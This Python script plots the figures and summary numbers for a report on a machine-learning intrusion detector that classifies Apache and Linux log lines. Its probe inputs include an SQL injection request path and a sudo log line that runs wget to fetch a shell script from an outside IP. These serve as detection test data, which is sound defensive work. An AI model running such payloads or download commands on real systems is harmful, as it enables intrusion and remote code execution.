r"""Generate every figure used in the project report from the saved experiment outputs.

Run from ml-hybrid:  ..\.venv\Scripts\python.exe report\make_figures.py
Writes report/figures/*.png and report/figures/numbers.json.
"""
import collections
import io
import json
import math
import sys
from contextlib import redirect_stdout
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
import bootstrap  # noqa: E402,F401
import matplotlib  # noqa: E402

matplotlib.use("Agg")
import matplotlib.pyplot as plt  # noqa: E402
import numpy as np  # noqa: E402
from matplotlib.patches import FancyArrowPatch, FancyBboxPatch  # noqa: E402

from src.features import (AUTH_CONTEXT_FEATURES, COMMON_FEATURES, FEATURE_NAMES, HTTP_FEATURES,  # noqa: E402
                          HTTP_HASH_FEATURES, LINUX_FEATURES, LINUX_HASH_FEATURES, PAYLOAD_FEATURES,
                          RESPONSE_FEATURES, extract_features)
from src.normalizer import parse_line  # noqa: E402
from src.pipeline import grouped_arrays, load_groups, masks  # noqa: E402
from src.tactics import tactic_units  # noqa: E402

OUT = ROOT / "report" / "figures"
OUT.mkdir(parents=True, exist_ok=True)
ART = ROOT / "artifacts"

# Reference categorical palette (fixed order), ink and surface colours.
BLUE, ORANGE, AQUA, YELLOW, MAGENTA = "#2a78d6", "#eb6834", "#1baf7a", "#eda100", "#e87ba4"
INK, INK2, GRID = "#0b0b0b", "#52514e", "#e4e3df"
FAMILY_LABEL = {"apache_access": "Apache web", "linux_auth": "Linux auth", "linux_syslog": "Linux syslog"}
MODEL_LABEL = {"random_forest": "Random Forest", "extra_trees": "Extra Trees", "xgboost": "XGBoost"}

plt.rcParams.update({
    "font.family": "DejaVu Sans", "font.size": 10, "axes.edgecolor": INK2, "axes.labelcolor": INK,
    "xtick.color": INK2, "ytick.color": INK2, "axes.spines.top": False, "axes.spines.right": False,
    "axes.grid": True, "grid.color": GRID, "grid.linewidth": 0.6, "axes.axisbelow": True,
    "figure.facecolor": "white", "axes.facecolor": "white", "legend.frameon": False,
})


def save(fig, name):
    fig.savefig(OUT / name, dpi=200, bbox_inches="tight")
    plt.close(fig)


def bar_labels(ax, bars, fmt="{:.2f}", pad=0.01):
    for bar in bars:
        h = bar.get_height()
        ax.text(bar.get_x() + bar.get_width() / 2, h + pad, fmt.format(h), ha="center", va="bottom", fontsize=8, color=INK2)


def load(name):
    return json.loads((ART / name).read_text(encoding="utf-8"))


metrics, significance, ablation, hybrid = (load(n) for n in ("metrics.json", "significance.json", "ablation.json", "hybrid_metrics.json"))
with redirect_stdout(io.StringIO()):
    groups, audit, manifest = load_groups(ROOT)
numbers = {}

# ---------------------------------------------------------------- Fig: architecture
fig, ax = plt.subplots(figsize=(10, 4.6))
ax.set_xlim(0, 100), ax.set_ylim(0, 46), ax.axis("off")


def box(x, y, w, h, text, color="#eef4fc", edge=BLUE, size=9):
    ax.add_patch(FancyBboxPatch((x, y), w, h, boxstyle="round,pad=0.4,rounding_size=1.2", fc=color, ec=edge, lw=1.2))
    ax.text(x + w / 2, y + h / 2, text, ha="center", va="center", fontsize=size, color=INK, wrap=True)


def arrow(x1, y1, x2, y2):
    ax.add_patch(FancyArrowPatch((x1, y1), (x2, y2), arrowstyle="-|>", mutation_scale=12, color=INK2, lw=1.1))


box(1, 19, 13, 9, "Raw logs\nApache access\nLinux auth\nLinux syslog", size=8.5)
box(18.5, 19, 13, 9, "Normaliser\n(parse fields,\nmask IPs/users)", size=8.5)
box(36, 19, 14, 9, "Feature\nextraction\n281 features", size=8.5)
box(55, 30, 20, 10, "Extra Trees classifier\n(status/size hidden)\nscore >= threshold", "#e8f6f0", AQUA, size=8.5)
box(55, 6, 20, 10, "404-burst scan rule\n>= 10 x 404 per IP\nwithin 60 s", "#fdf0ea", ORANGE, size=8.5)
box(81, 30, 17, 10, "known-attack\n+ ATT&CK tactic\n(tactic model)", "#e8f6f0", AQUA, size=8.5)
box(81, 6, 17, 10, "scan-behaviour\n(Reconnaissance)", "#fdf0ea", ORANGE, size=8.5)
box(81, 18.5, 17, 7, "benign", "#f4f4f2", INK2, size=8.5)
arrow(14.8, 23.5, 17.9, 23.5), arrow(32.3, 23.5, 35.4, 23.5)
arrow(50.8, 25, 54.4, 34), arrow(50.8, 22, 54.4, 12)
arrow(75.8, 35, 80.4, 35), arrow(75.8, 11, 80.4, 11)
arrow(75.8, 32, 80.4, 23), arrow(75.8, 14, 80.4, 20.5)
ax.text(1, 43, "Training: train captures -> fit models;  validation captures -> thresholds and model choice;  "
        "test captures -> reported once", fontsize=8.5, color=INK2)
save(fig, "fig_architecture.png")

# ---------------------------------------------------------------- Fig: dataset splits
splits = ("train", "validation", "test")
counts = {f: {s: 0 for s in splits} for f in FAMILY_LABEL}
attacks = {f: {s: 0 for s in splits} for f in FAMILY_LABEL}
captures = {f: {s: set() for s in splits} for f in FAMILY_LABEL}
for g in groups:
    counts[g["log_type"]][g["split"]] += sum(g["counts"])
    attacks[g["log_type"]][g["split"]] += g["counts"][1]
    captures[g["log_type"]][g["split"]].update(g["capture_counts"])
numbers["dataset"] = {f: {s: {"lines": counts[f][s], "attack": attacks[f][s], "captures": len(captures[f][s])} for s in splits} for f in FAMILY_LABEL}
numbers["context_lines"] = {f: audit["target_counts"][f]["context_only"] for f in FAMILY_LABEL}
numbers["raw_records"] = audit["raw_records"]
fig, ax = plt.subplots(figsize=(7.5, 3.6))
x = np.arange(3)
for i, (s, c) in enumerate(zip(splits, (BLUE, ORANGE, AQUA))):
    bars = ax.bar(x + (i - 1) * 0.26, [counts[f][s] for f in FAMILY_LABEL], 0.24, color=c, label=s.capitalize(), edgecolor="white", linewidth=1)
    bar_labels(ax, bars, "{:.0f}", pad=40)
ax.set_xticks(x, [FAMILY_LABEL[f] for f in FAMILY_LABEL]), ax.set_ylabel("Labelled log lines (50% attack)")
ax.legend(ncols=3, loc="upper left")
save(fig, "fig_dataset_splits.png")

# ---------------------------------------------------------------- Fig: tactic distribution
tx, tt, tw, tf = tactic_units(groups, {"train", "validation", "test"})
tactic_totals = collections.Counter()
for t, w in zip(tt, tw):
    tactic_totals[t] += int(w)
numbers["tactic_totals"] = dict(tactic_totals.most_common())
fig, ax = plt.subplots(figsize=(7.5, 3.8))
items = tactic_totals.most_common()[::-1]
bars = ax.barh([k for k, _ in items], [v for _, v in items], color=BLUE, height=0.6)
for bar in bars:
    ax.text(bar.get_width() + 15, bar.get_y() + bar.get_height() / 2, f"{int(bar.get_width())}", va="center", fontsize=8, color=INK2)
ax.set_xlabel("Attack lines (all splits)"), ax.grid(axis="y", visible=False)
save(fig, "fig_tactics.png")

# ---------------------------------------------------------------- Fig: feature groups
feature_groups = [("HTTP request shape", HTTP_FEATURES), ("Payload attack markers", PAYLOAD_FEATURES), ("Common", COMMON_FEATURES),
                  ("Linux message", LINUX_FEATURES), ("Auth history (5/30 min)", AUTH_CONTEXT_FEATURES),
                  ("Hashed URL tokens", HTTP_HASH_FEATURES), ("Hashed message tokens", LINUX_HASH_FEATURES)]
numbers["feature_groups"] = {n: len(f) for n, f in feature_groups}
fig, ax = plt.subplots(figsize=(7.5, 3.2))
bars = ax.barh([n for n, _ in feature_groups][::-1], [len(f) for _, f in feature_groups][::-1], color=AQUA, height=0.6)
for bar in bars:
    ax.text(bar.get_width() + 1.5, bar.get_y() + bar.get_height() / 2, f"{int(bar.get_width())}", va="center", fontsize=8, color=INK2)
ax.set_xlabel(f"Number of features (total {len(FEATURE_NAMES)})"), ax.grid(axis="y", visible=False)
save(fig, "fig_feature_groups.png")

# ---------------------------------------------------------------- Fig: model comparison (held-out F1 per family)
comparison = {m["name"]: m for m in metrics["model_comparison"]}
numbers["model_comparison"] = {name: {"validation_macro_f1": m["validation_macro_f1"], "test_macro_f1": m["test_macro_f1"],
                                      "fit_seconds": m["fit_seconds"], "thresholds": m["validation_thresholds"],
                                      "test": {f: {k: m["test"][f][k] for k in ("attack_precision", "attack_recall", "attack_f1", "confusion_matrix", "roc_auc", "average_precision")} for f in FAMILY_LABEL}}
                               for name, m in comparison.items()}
fig, ax = plt.subplots(figsize=(7.5, 3.6))
for i, (name, c) in enumerate(zip(MODEL_LABEL, (BLUE, ORANGE, AQUA))):
    bars = ax.bar(x + (i - 1) * 0.26, [comparison[name]["test"][f]["attack_f1"] for f in FAMILY_LABEL], 0.24, color=c,
                  label=MODEL_LABEL[name], edgecolor="white", linewidth=1)
    bar_labels(ax, bars)
ax.set_xticks(x, [FAMILY_LABEL[f] for f in FAMILY_LABEL]), ax.set_ylim(0, 1.22), ax.set_ylabel("Held-out test F1 (per-line model)")
ax.set_yticks([0, 0.2, 0.4, 0.6, 0.8, 1.0])
ax.legend(ncols=3, loc="upper center")
save(fig, "fig_model_f1.png")

# ---------------------------------------------------------------- Fig: CV distribution
cv = significance["cross_validation"]
fig, ax = plt.subplots(figsize=(7.5, 3.4))
data = [cv["models"][n]["macro_f1"]["scores"] for n in MODEL_LABEL]
parts = ax.boxplot(data, orientation="horizontal", widths=0.5, patch_artist=True, medianprops={"color": INK, "lw": 1.4},
                   whiskerprops={"color": INK2}, capprops={"color": INK2}, flierprops={"marker": "o", "markersize": 4, "markeredgecolor": INK2})
for patch, c in zip(parts["boxes"], (BLUE, ORANGE, AQUA)):
    patch.set_facecolor(c), patch.set_alpha(0.35), patch.set_edgecolor(c)
rng = np.random.default_rng(0)
for i, (vals, c) in enumerate(zip(data, (BLUE, ORANGE, AQUA)), start=1):
    ax.scatter(vals, i + rng.uniform(-0.12, 0.12, len(vals)), s=12, color=c, zorder=3)
ax.set_yticks([1, 2, 3], [MODEL_LABEL[n] for n in MODEL_LABEL]), ax.set_xlabel("Macro F1 per fold (5 folds x 5 repeats, grouped by capture)")
ax.grid(axis="y", visible=False)
save(fig, "fig_cv_boxplot.png")
numbers["significance"] = {
    "held_out_macro_f1": significance["held_out"]["macro_f1"],
    "capture_ci": {n: significance["held_out"]["bootstrap_captures"]["models"][n]["ci95"] for n in MODEL_LABEL},
    "record_ci": {n: significance["held_out"]["bootstrap_records"]["models"][n]["ci95"] for n in MODEL_LABEL},
    "bootstrap_capture_pairs": significance["held_out"]["bootstrap_captures"]["pairs"],
    "bootstrap_record_pairs": significance["held_out"]["bootstrap_records"]["pairs"],
    "mcnemar": significance["held_out"]["mcnemar"],
    "inference_ms": significance["held_out"]["inference_ms_per_1000_records"],
    "cv": {n: {k: {"mean": cv["models"][n][k]["mean"], "std": cv["models"][n][k]["std"]} for k in ("macro_f1", "macro_ap")} for n in MODEL_LABEL},
    "cv_pairs": cv["pairs"], "friedman": cv["friedman"],
}

# ---------------------------------------------------------------- Fig: status-code shortcut
from sklearn.ensemble import ExtraTreesClassifier  # noqa: E402
from src.models import FeatureSubset  # noqa: E402
from train import equal_family_weights  # noqa: E402

train_x, train_y, train_w, _ = grouped_arrays(groups, "train")


def et(excluded):
    model = FeatureSubset(ExtraTreesClassifier(n_estimators=300, max_features="sqrt", min_samples_leaf=2, random_state=42, n_jobs=-1), excluded)
    return model.fit(train_x, train_y, sample_weight=equal_family_weights(train_x, train_w))


sees, final = et(()), et(tuple(RESPONSE_FEATURES))
probe = []
for label, path in (("about", "/about.html"), ("logo", "/images/logo.gif"), ("SQLi", "/product.php?id=1%27%20OR%201=1--")):
    for status, size in ((200, 3400), (404, 656)):
        line = f'192.0.2.10 - - [23/Mar/2021:10:30:00 +0000] "GET {path} HTTP/1.1" {status} {size} "-" "Mozilla/5.0"'
        xv = np.array([[extract_features(parse_line(line))[n] for n in FEATURE_NAMES]])
        probe.append({"request": label, "status": status, "sees_status": float(sees.predict_proba(xv)[0, 1]), "final": float(final.predict_proba(xv)[0, 1])})
numbers["shortcut_probe"] = probe
numbers["shortcut_probe_v1"] = {"about_200": 0.20, "about_404": 0.88, "gif_200": 0.02, "gif_404": 0.80, "sqli_200": 0.33, "sqli_404": 0.93}
fig, axes = plt.subplots(1, 2, figsize=(9, 3.4), gridspec_kw={"width_ratios": [1.5, 1]})
ax = axes[0]
labels = [f"{p['request']}\n{p['status']}" for p in probe]
xx = np.arange(len(probe))
b1 = ax.bar(xx - 0.2, [p["sees_status"] for p in probe], 0.38, color=ORANGE, label="Model that sees status", edgecolor="white")
b2 = ax.bar(xx + 0.2, [p["final"] for p in probe], 0.38, color=BLUE, label="Final model (status hidden)", edgecolor="white")
ax.axhline(0.65, color=INK2, lw=1, ls="--"), ax.text(-0.45, 0.67, "web threshold 0.65", ha="left", fontsize=8, color=INK2)
ax.set_xticks(xx, labels, fontsize=8), ax.set_ylim(0, 1.2), ax.set_ylabel("Attack score"), ax.legend(loc="upper left", fontsize=8, ncols=2)
ax = axes[1]
names = [("v1_features", "no payload\n(status visible)"), ("payload", "payload\n(status visible)"), ("payload_no_resp", "payload\n(status hidden)")]
vals = [ablation[k]["apache_flip_rate"] * 100 for k, _ in names]
bars = ax.bar([n for _, n in names], vals, color=[INK2, ORANGE, BLUE], width=0.55)
bar_labels(ax, bars, "{:.1f}%", pad=0.5)
ax.set_ylabel("Flip rate on held-out web lines (%)"), ax.tick_params(axis="x", labelsize=8)
save(fig, "fig_shortcut.png")
numbers["ablation"] = {k: {kk: ablation[k][kk] for kk in ("validation_macro_f1", "test_macro_f1", "test_f1", "apache_flip_rate")} for k, _ in names}

# ---------------------------------------------------------------- Fig: full web system
system = hybrid["web_system"]
numbers["web_system"] = system
numbers["web_breakdown"] = hybrid["web_breakdown"]
setups = [("model_only", "Model only"), ("rule_only", "Scan rule only"), ("model_plus_rule", "Model + scan rule")]
fig, ax = plt.subplots(figsize=(7.5, 3.4))
xs = np.arange(3)
for i, (metric, c, lab) in enumerate((("precision", BLUE, "Precision"), ("recall", ORANGE, "Recall"), ("f1", AQUA, "F1"))):
    bars = ax.bar(xs + (i - 1) * 0.26, [system[k][metric] for k, _ in setups], 0.24, color=c, label=lab, edgecolor="white")
    bar_labels(ax, bars)
ax.set_xticks(xs, [n for _, n in setups]), ax.set_ylim(0, 1.25), ax.set_ylabel("Held-out web test"), ax.legend(ncols=3, loc="upper center")
ax.set_yticks([0, 0.2, 0.4, 0.6, 0.8, 1.0])
save(fig, "fig_web_system.png")

# ---------------------------------------------------------------- Fig: Linux threshold curves (validation)
bundle = __import__("joblib").load(ART / "hybrid_model.joblib")
vx, vy, vw, _ = grouped_arrays(groups, "validation")
vscore = bundle["supervised"]["model"].predict_proba(vx)[:, 1]
grid = np.round(np.arange(0.05, 0.96, 0.05), 2)
fig, axes = plt.subplots(1, 2, figsize=(9, 3.3), sharey=True)
curves = {}
for ax, family in zip(axes, ("linux_auth", "linux_syslog")):
    m = masks(vx)[family]
    prec, rec = [], []
    for t in grid:
        p = vscore[m] >= t
        tp = vw[m][p & (vy[m] == 1)].sum(); fp = vw[m][p & (vy[m] == 0)].sum(); fn = vw[m][~p & (vy[m] == 1)].sum()
        prec.append(tp / max(1, tp + fp)); rec.append(tp / max(1, tp + fn))
    curves[family] = {"threshold": grid.tolist(), "precision": prec, "recall": rec}
    ax.plot(grid, prec, color=BLUE, lw=2, label="Precision"), ax.plot(grid, rec, color=ORANGE, lw=2, label="Recall")
    for t, ls in ((bundle["supervised"]["thresholds"][family], "--"), (bundle["supervised"]["sensitive_thresholds"][family], ":")):
        ax.axvline(t, color=INK2, lw=1, ls=ls)
    ax.set_title(FAMILY_LABEL[family], fontsize=10), ax.set_xlabel("Decision threshold"), ax.set_ylim(0.2, 1.02)
axes[0].set_ylabel("Validation value"), axes[0].legend(loc="lower left", fontsize=8)
axes[1].text(0.52, 0.25, "dashed = balanced\ndotted = sensitive", fontsize=8, color=INK2)
save(fig, "fig_threshold_curves.png")
numbers["threshold_curves"] = curves

# ---------------------------------------------------------------- Fig: FNR line vs step
points, steps = hybrid["operating_points"], hybrid["attack_steps"]
numbers["operating_points"], numbers["attack_steps"] = points, steps
fig, ax = plt.subplots(figsize=(7.5, 3.2))
fams = ["linux_auth", "linux_syslog"]
line_fnr = [points["balanced"][f]["false_negative_rate"] * 100 for f in fams]
sens_fnr = [points["sensitive"][f]["false_negative_rate"] * 100 for f in fams]
step_fnr = [(1 - steps["balanced"][f]["detected"] / steps["balanced"][f]["steps"]) * 100 for f in fams]
xf = np.arange(2)
for off, vals, c, lab in ((-0.26, line_fnr, ORANGE, "Line level, balanced"), (0, sens_fnr, YELLOW, "Line level, sensitive"),
                          (0.26, step_fnr, BLUE, "Attack-step level")):
    bars = ax.bar(xf + off, vals, 0.24, color=c, label=lab, edgecolor="white")
    bar_labels(ax, bars, "{:.1f}%", pad=0.3)
ax.set_xticks(xf, [FAMILY_LABEL[f] for f in fams]), ax.set_ylabel("False negative rate, held-out test (%)"), ax.set_ylim(0, 22)
ax.legend(loc="upper left", fontsize=8)
save(fig, "fig_fnr.png")

# ---------------------------------------------------------------- Fig: tactic confusion matrix
t = hybrid["tactic"]["test"]
labels_t = t["confusion_labels"]
cm = np.asarray(t["confusion_matrix"], dtype=float)
rows = cm.sum(axis=1, keepdims=True)
norm = np.divide(cm, rows, out=np.zeros_like(cm), where=rows > 0)
fig, ax = plt.subplots(figsize=(7.6, 6.2))
from matplotlib.colors import LinearSegmentedColormap  # noqa: E402
cmap = LinearSegmentedColormap.from_list("blue", ["#ffffff", "#cde2fb", "#86b6ef", "#2a78d6", "#184f95", "#0d366b"])
ax.imshow(norm, cmap=cmap, vmin=0, vmax=1)
ax.set_xticks(range(len(labels_t)), labels_t, rotation=55, ha="right", fontsize=8)
ax.set_yticks(range(len(labels_t)), labels_t, fontsize=8)
for i in range(len(labels_t)):
    for j in range(len(labels_t)):
        if cm[i, j]:
            ax.text(j, i, int(cm[i, j]), ha="center", va="center", fontsize=7, color="white" if norm[i, j] > 0.5 else INK)
ax.set_xlabel("Predicted tactic"), ax.set_ylabel("True tactic"), ax.grid(False)
save(fig, "fig_tactic_confusion.png")
numbers["tactic"] = hybrid["tactic"]
numbers["isolation_forest"] = hybrid["isolation_forest_experiment"]
numbers["thresholds"] = {"balanced": hybrid["supervised_thresholds"], "sensitive": hybrid["sensitive_thresholds"]}


# ---------------------------------------------------------------- Fig: terminal outputs (real program output)
def terminal(text, name, width=10.5):
    lines = text.rstrip("\n").split("\n")
    fig = plt.figure(figsize=(width, 0.19 * len(lines) + 0.4))
    fig.patch.set_facecolor("#1a1a19")
    fig.text(0.01, 0.98, "\n".join(lines), va="top", ha="left", family="DejaVu Sans Mono", fontsize=7.6, color="#f0efec")
    save(fig, name)


import analyze  # noqa: E402

buffer = io.StringIO()
with redirect_stdout(buffer):
    analyze.main([str(ROOT / "samples/access.log"), str(ROOT / "samples/auth.log"), "--all"])
cli = [ln if len(ln) <= 132 else ln[:129] + "..." for ln in buffer.getvalue().splitlines()]
terminal("> python analyze.py samples/access.log samples/auth.log --all\n" + "\n".join(cli), "fig_cli_output.png")

model = bundle["supervised"]["model"]
line = "Mar 23 10:41:00 server sudo:     root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.9/x.sh"
event = parse_line(line)
xv = np.array([[extract_features(event)[n] for n in FEATURE_NAMES]])
votes = sum(tree.predict_proba(xv[:, model.columns_])[0, 1] > 0.5 for tree in model.estimator_.estimators_)
score = model.predict_proba(xv)[0, 1]
probs = bundle["tactic"]["model"].predict_proba(xv)[0]
top = np.argsort(probs)[::-1][:3]
walk = (f"line      : {line}\nlog type  : {event['log_type']}\n"
        f"votes     : {votes}/{len(model.estimator_.estimators_)} trees vote attack, average score {score:.3f}\n"
        f"balanced  : threshold {bundle['supervised']['thresholds'][event['log_type']]} -> {'ATTACK' if score >= bundle['supervised']['thresholds'][event['log_type']] else 'ok'}\n"
        f"sensitive : threshold {bundle['supervised']['sensitive_thresholds'][event['log_type']]} -> {'ATTACK' if score >= bundle['supervised']['sensitive_thresholds'][event['log_type']] else 'ok'}\n"
        f"tactic    : " + ", ".join(f"{bundle['tactic']['model'].classes_[i]} {probs[i]:.0%}" for i in top))
terminal(walk, "fig_walkthrough.png", width=10.5)
numbers["walkthrough"] = {"votes": int(votes), "score": float(score)}

(OUT / "numbers.json").write_text(json.dumps(numbers, indent=2, default=float), encoding="utf-8")
print("figures:", sorted(p.name for p in OUT.glob("*.png")))
